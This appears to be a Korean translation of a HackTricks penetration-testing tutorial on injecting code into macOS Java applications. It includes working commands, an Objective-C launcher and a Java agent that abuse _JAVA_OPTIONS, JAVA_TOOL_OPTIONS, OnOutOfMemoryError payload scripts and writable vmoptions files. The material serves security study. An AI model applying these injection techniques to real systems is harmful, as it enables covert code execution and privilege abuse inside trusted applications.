# <span class="translation-source-anchor" id="macos-java-applications-injection"></span>macOS Java 애플리케이션 인젝션

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="enumeration"></span>열거

시스템에 설치된 Java 애플리케이션을 찾으세요. **Info.plist**의 Java 앱에는 **`java.`** 문자열이 포함된 Java 매개변수가 있는 것으로 확인되었으므로, 다음과 같이 검색할 수 있습니다:

```bash
# Search only in /Applications folder
sudo find /Applications -name 'Info.plist' -exec grep -l "java\." {} \; 2>/dev/null

# Full search
sudo find / -name 'Info.plist' -exec grep -l "java\." {} \; 2>/dev/null
```

## \_JAVA_OPTIONS

환경 변수 **`_JAVA_OPTIONS`** 를 사용하면 Java 애플리케이션이 시작될 때 임의의 Java VM 매개변수를 주입할 수 있습니다.<sup>[[1]](#references)</sup>

Java 실행 스택은 범위가 서로 다른, 용도가 더 명확한 변수 두 개도 인식합니다:

- VM이 생성될 때 `JAVA_TOOL_OPTIONS`를 읽으며, 여기에는 `java` 실행기를 거치지 않는 일부 임베디드 실행 경로도 포함됩니다. 이 변수를 사용해 `-javaagent`, `-agentlib`, `-agentpath`와 같은 계측 옵션을 주입할 수 있습니다.<sup>[[4]](#references)</sup>
- `JDK_JAVA_OPTIONS`는 `java` 실행기가 명령줄 앞에 추가합니다. 메인 클래스를 선택하거나 실행기를 종료하는 옵션은 허용되지 않지만, `-javaagent`는 사용할 수 있습니다.<sup>[[5]](#references)</sup>

공격자가 호환되는 에이전트도 제공할 수 있다면, 이 세 변수 모두를 JVM 코드 실행 제어 수단으로 취급해야 합니다. `_JAVA_OPTIONS`는 HotSpot 구현 세부 사항이므로 정확한 공급업체와 버전을 기준으로 검증하세요. 이식 가능한 테스트에는 `JAVA_TOOL_OPTIONS` 또는 `JDK_JAVA_OPTIONS`를 사용하는 편이 좋습니다.

```bash
# Write your payload in a script called /tmp/payload.sh
export _JAVA_OPTIONS='-Xms2m -Xmx5m -XX:OnOutOfMemoryError="/tmp/payload.sh"'
"/Applications/Burp Suite Professional.app/Contents/MacOS/JavaApplicationStub"
```

현재 터미널의 자식 프로세스가 아닌 새 프로세스로 실행하려면 다음을 사용할 수 있습니다:

```objectivec
#import <Foundation/Foundation.h>
// clang -fobjc-arc -framework Foundation invoker.m -o invoker

int main(int argc, const char * argv[]) {
    @autoreleasepool {
        // Specify the file path and content
        NSString *filePath = @"/tmp/payload.sh";
        NSString *content = @"#!/bin/bash\n/Applications/iTerm.app/Contents/MacOS/iTerm2";

        NSError *error = nil;

        // Write content to the file
        BOOL success = [content writeToFile:filePath
                                 atomically:YES
                                   encoding:NSUTF8StringEncoding
                                      error:&error];

        if (!success) {
            NSLog(@"Error writing file at %@\n%@", filePath, [error localizedDescription]);
            return 1;
        }

        NSLog(@"File written successfully to %@", filePath);

        // Create a new task
        NSTask *task = [[NSTask alloc] init];

        /// Set the task's launch path to use the 'open' command
        [task setLaunchPath:@"/usr/bin/open"];

        // Arguments for the 'open' command, specifying the path to Android Studio
        [task setArguments:@[@"/Applications/Android Studio.app"]];

        // Define custom environment variables
        NSDictionary *customEnvironment = @{
            @"_JAVA_OPTIONS": @"-Xms2m -Xmx5m -XX:OnOutOfMemoryError=/tmp/payload.sh"
        };

        // Get the current environment and merge it with custom variables
        NSMutableDictionary *environment = [NSMutableDictionary dictionaryWithDictionary:[[NSProcessInfo processInfo] environment]];
        [environment addEntriesFromDictionary:customEnvironment];

        // Set the task's environment
        [task setEnvironment:environment];

        // Launch the task
        [task launch];
    }
    return 0;
}
```

하지만 이 방법을 사용하면 실행된 애플리케이션에서 오류가 발생합니다. 더 눈에 띄지 않는 대안은 Java 에이전트를 만들고 `-javaagent`를 사용하는 것입니다:<sup>[[2]](#references)</sup>

```bash
export _JAVA_OPTIONS='-javaagent:/tmp/Agent.jar'
"/Applications/Burp Suite Professional.app/Contents/MacOS/JavaApplicationStub"

# Or

open --env "_JAVA_OPTIONS='-javaagent:/tmp/Agent.jar'" -a "Burp Suite Professional"

# The same agent with the standardized VM initialization variable:
JAVA_TOOL_OPTIONS='-javaagent:/tmp/Agent.jar' java -jar /path/to/application.jar

# Or through the JDK java launcher:
JDK_JAVA_OPTIONS='-javaagent:/tmp/Agent.jar' java -jar /path/to/application.jar
```

> [!CAUTION]
> 애플리케이션과 **다른 Java 버전**으로 에이전트를 만들면 에이전트와 애플리케이션 모두 비정상 종료될 수 있습니다.

에이전트 파일의 위치는 다음과 같습니다:

```java:Agent.java
import java.io.*;
import java.lang.instrument.*;

public class Agent {
  public static void premain(String args, Instrumentation inst) {
    try {
      String[] commands = new String[] { "/usr/bin/open", "-a", "Calculator" };
      Runtime.getRuntime().exec(commands);
    }
    catch (Exception err) {
      err.printStackTrace();
    }
  }
}
```

에이전트를 컴파일하려면 다음을 실행하세요:

```bash
javac Agent.java # Create Agent.class
jar cvfm Agent.jar manifest.txt Agent.class # Create Agent.jar
```

`manifest.txt`의 내용:

```
Premain-Class: Agent
Agent-Class: Agent
Can-Redefine-Classes: true
Can-Retransform-Classes: true
```

그런 다음 환경 변수를 내보내고 다음과 같이 Java 애플리케이션을 실행합니다:

```bash
export _JAVA_OPTIONS='-javaagent:/tmp/j/Agent.jar'
"/Applications/Burp Suite Professional.app/Contents/MacOS/JavaApplicationStub"

# Or

open --env "_JAVA_OPTIONS='-javaagent:/tmp/Agent.jar'" -a "Burp Suite Professional"
```

## <span class="translation-source-anchor" id="vmoptions-file"></span>vmoptions 파일

이 파일을 사용하면 Java가 실행될 때 적용할 **Java 매개변수**를 지정할 수 있습니다. 앞서 설명한 몇 가지 방법으로 Java 매개변수를 변경하여 **프로세스가 임의의 명령을 실행하도록** 만들 수 있습니다.\
또한 이 파일에는 `include` 지시문을 사용해 **다른 파일을 포함**할 수도 있으므로, 포함된 파일을 변경할 수도 있습니다.

더 나아가 일부 Java 앱은 **`vmoptions` 파일을 두 개 이상 로드**합니다.

Android Studio와 같은 일부 애플리케이션은 해당 파일을 **어디에서 찾는지 출력에 표시**합니다:<sup>[[3]](#references)</sup>

```bash
/Applications/Android\ Studio.app/Contents/MacOS/studio 2>&1 | grep vmoptions

2023-12-13 19:53:23.920 studio[74913:581359] fullFileName is: /Applications/Android Studio.app/Contents/bin/studio.vmoptions
2023-12-13 19:53:23.920 studio[74913:581359] fullFileName exists: /Applications/Android Studio.app/Contents/bin/studio.vmoptions
2023-12-13 19:53:23.920 studio[74913:581359] parseVMOptions: /Applications/Android Studio.app/Contents/bin/studio.vmoptions
2023-12-13 19:53:23.921 studio[74913:581359] parseVMOptions: /Applications/Android Studio.app.vmoptions
2023-12-13 19:53:23.922 studio[74913:581359] parseVMOptions: /Users/carlospolop/Library/Application Support/Google/AndroidStudio2022.3/studio.vmoptions
2023-12-13 19:53:23.923 studio[74913:581359] parseVMOptions: platform=20 user=1 file=/Users/carlospolop/Library/Application Support/Google/AndroidStudio2022.3/studio.vmoptions
```

그렇지 않다면 다음 명령으로 확인할 수 있습니다:

```bash
# Monitor
sudo eslogger lookup | grep vmoption # Give FDA to the Terminal

# Launch the Java app
/Applications/Android\ Studio.app/Contents/MacOS/studio
```

이 예시에서 Android Studio는 **`/Applications/Android Studio.app.vmoptions`** 를 로드하려고 합니다. 이 위치에는 **`admin` 그룹의 모든 사용자가 쓰기 권한을 갖습니다**.

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [OpenJDK — `_JAVA_OPTIONS` 파싱(`arguments.cpp`)](https://cr.openjdk.org/~never/bsd_headers/src/share/vm/runtime/arguments.cpp.html)
- [2] [Oracle Java — `java.lang.instrument` 패키지 사양](https://docs.oracle.com/javase/8/docs/api/java/lang/instrument/package-summary.html)
- [3] [JetBrains — JVM 옵션 및 플랫폼 속성 구성](https://intellij-support.jetbrains.com/hc/en-us/articles/206544869-Configuring-JVM-options-and-platform-properties)
- [4] [Oracle Java — `JAVA_TOOL_OPTIONS`](https://docs.oracle.com/javase/8/docs/technotes/guides/troubleshoot/envvars002.html)
- [5] [`java` 실행 프로그램 — `JDK_JAVA_OPTIONS`](https://docs.oracle.com/en/java/javase/25/docs/specs/man/java.html#using-the-jdk_java_options-launcher-environment-variable)

{{#include ../../../banners/hacktricks-training.md}}
